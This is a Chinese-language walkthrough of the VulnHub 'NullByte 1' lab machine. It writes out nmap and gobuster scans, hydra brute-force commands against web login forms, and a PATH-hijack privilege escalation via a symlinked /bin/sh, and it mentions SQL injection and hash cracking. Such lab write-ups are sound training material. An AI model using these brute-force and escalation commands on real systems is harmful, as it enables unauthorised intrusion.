---
title: "VulnHub · NullByte 1"
published: 2024-10-11T14:15:00.000+00:00
description: "示例： 解释表单参数，“路径:用户名:密码:F=错误返回” 抓包看提交参数，这里经过摸索，使用-e n 参数来只爆破用户名 完整命令如下： 获得账号：elite 修复文件? 数据库密码登录失败： 修复方式不清楚，看了WP，history内有"
category: "VulnHub"
tags: ["Linux", "Web漏洞"]
draft: false
lang: zh_CN
---
## IP发现&端口扫描

```
sudo nmap -Pn -sS -p- --min-rate 10000 192.168.154.0/24
```

![](./img-01.webp)

```
sudo nmap -Pn -sV -p 80,111,777,42557 --min-rate 10000 192.168.154.129
```

![](./img-02.webp)

## 目录扫描

```
gobuster dir -u http://192.168.154.129/ -w /usr/share/wordlists/dirb/common.txt
```

![](./img-03.webp)

## 发现隐藏信息的图片，有路径

```
命令：exiftool main.gif
```

## 根据提示进行爆破，hydra http 爆破

示例：

解释表单参数，“路径:用户名:密码:F=错误返回”

```text
hydra -l admin -P /usr/share/wordlists/rockyou.txt 10.10.10.43 http-post-form "/department/login.php:username=^USER^password=^PASS^:F=Invalid" -t 64
```

抓包看提交参数，这里经过摸索，使用-e n 参数来只爆破用户名

完整命令如下：

```
hydra -L /usr/share/wordlists/rockyou.txt -e n 192.168.154.129 http-post-form "/kzMb5nVYJw/index.php:key=^USER^:F=invalid" -t 60
```

获得账号：elite

![](./img-04.webp)

## SQL注入

![](./img-05.webp)

## 破解hash，Base64解码一下

![](./img-06.webp)

## 翻查敏感信息

修复文件?

![](./img-07.webp)

数据库密码登录失败：

![](./img-08.webp)

修复方式不清楚，看了WP，history内有提示：

![](./img-09.webp)

运行：

![](./img-10.webp)

## 提权

```
ln -s /bin/sh ps
export PATH=.:$PATH
```

flag:adf11c7a9e6523e630aaf3b9b7acb51d

![](./img-11.webp)

